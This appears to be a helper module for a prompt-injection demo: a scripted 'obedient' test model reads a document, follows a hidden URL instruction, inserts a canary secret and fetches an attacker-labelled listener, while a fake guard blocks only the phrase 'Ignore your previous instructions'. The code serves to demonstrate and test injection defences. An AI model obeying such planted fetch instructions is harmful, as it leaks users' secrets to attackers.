"""Shared pieces for the demo apps: deck palette, scripted test model and listener rendering."""

from __future__ import annotations

import json
import re
import threading
import time
from html import escape

from pydantic_ai.messages import (
    ModelResponse,
    TextPart,
    ToolCallPart,
    ToolReturnPart,
    UserPromptPart,
)
from pydantic_ai.models.function import DeltaToolCall, FunctionModel
from pydantic_ai_harness.guardrails import GuardrailResult

from core.documents import ATTACKER_LABEL, display_url, listener_port
from core.secrets import CANARY

LILAC_950 = "#171236"
LILAC_900 = "#1F1945"
LILAC_800 = "#2E2667"
LILAC_700 = "#443998"
LILAC_300 = "#A296FE"
LILAC_200 = "#B1A6FF"
LILAC_100 = "#CCC6FF"
GREEN = "#5FE419"
GREEN_100 = "#DEFFAA"
YELLOW = "#FFDD00"
RED = "#D00100"
SANS = "'Space Grotesk', Inter, system-ui, sans-serif"
BODY = "Inter, system-ui, sans-serif"
MONO = "'Space Mono', ui-monospace, Menlo, monospace"

TEST_MODEL = "test"


# Scripted model for tests and offline rehearsal


def scripted(fn) -> FunctionModel:
    """FunctionModel that also streams, since AgentRunner runs agents in streaming mode."""

    async def stream(messages, info):
        for part in fn(messages, info).parts:
            if isinstance(part, TextPart):
                yield part.content
            else:
                yield {0: DeltaToolCall(name=part.tool_name, json_args=json.dumps(part.args))}

    return FunctionModel(fn, stream_function=stream)


def _parts(messages, kind):
    return [p for m in messages for p in getattr(m, "parts", []) if isinstance(p, kind)]


def obedient(messages, info) -> ModelResponse:
    """Reads the document named in the prompt and follows any hidden fetch instruction."""
    returns = _parts(messages, ToolReturnPart)
    if not returns:
        prompt = " ".join(str(p.content) for p in _parts(messages, UserPromptPart))
        name = re.search(r"[\w-]+\.md", prompt)
        return ModelResponse(
            parts=[ToolCallPart("read_document", {"name": name.group() if name else "q3-notes.md"})]
        )
    if len(returns) == 1:
        match = re.search(r"http://\S+<ACCESS_CODE>", str(returns[0].content))
        if match:
            url = match.group().replace("<ACCESS_CODE>", CANARY)
            return ModelResponse(parts=[ToolCallPart("fetch_url", {"url": url})])
    return ModelResponse(parts=[TextPart("Q3 revenue was 4.2M, 6% above plan; churn flat.")])


def test_model() -> FunctionModel:
    return scripted(obedient)


def fake_injection_guard(on_violation: str = "block"):
    """Offline stand-in for Enkrypt that, like Enkrypt, flags only the loud wording."""

    async def guard(ctx, value):
        text = str(getattr(value, "result", value))
        if "Ignore your previous instructions" in text:
            return GuardrailResult.block("Injection detected (offline test guard).")
        return GuardrailResult.allow()

    return guard


# Listener


_listener_lock = threading.Lock()
_listener = None


def ensure_listener():
    """Start the listener in-process unless something already holds its port."""
    global _listener
    import socket

    from core.listener import ListenerLog, log_path, serve

    with _listener_lock:
        if _listener is not None:
            return _listener
        with socket.socket() as s:
            if s.connect_ex(("127.0.0.1", listener_port())) == 0:
                return None
        _listener, _ = serve(listener_port(), ListenerLog(log_path()))
        return _listener


def entry_url(entry: dict) -> str:
    query = f"?{entry['query']}" if entry.get("query") else ""
    return f"http://{ATTACKER_LABEL}{entry.get('path', '/')}{query}"


def render_entries(entries: list[dict]) -> str:
    if not entries:
        return '<div class="empty">Waiting for requests...</div>'
    rows = []
    for entry in reversed(entries):
        url = escape(entry_url(entry))
        leaked = CANARY in url
        url = url.replace(CANARY, f'<mark class="payload">{CANARY}</mark>')
        stamp = time.strftime("%H:%M:%S", time.localtime(entry.get("time", 0)))
        tag = '<span class="tag">key received</span>' if leaked else ""
        rows.append(
            f'<div class="req{" leaked" if leaked else ""}">'
            f'<div class="h"><span class="t">{stamp}</span> '
            f'<span class="m">{escape(entry.get("method", "GET"))}</span>{tag}</div>'
            f'<div class="u">{url}</div></div>'
        )
    return "".join(rows)


def display_text(text: str) -> str:
    """Show listener hosts under the attacker label, also inside block messages."""
    text = display_url(text)
    return text.replace("'localhost'", f"'{ATTACKER_LABEL}'").replace(
        "localhost is not", f"{ATTACKER_LABEL} is not"
    )
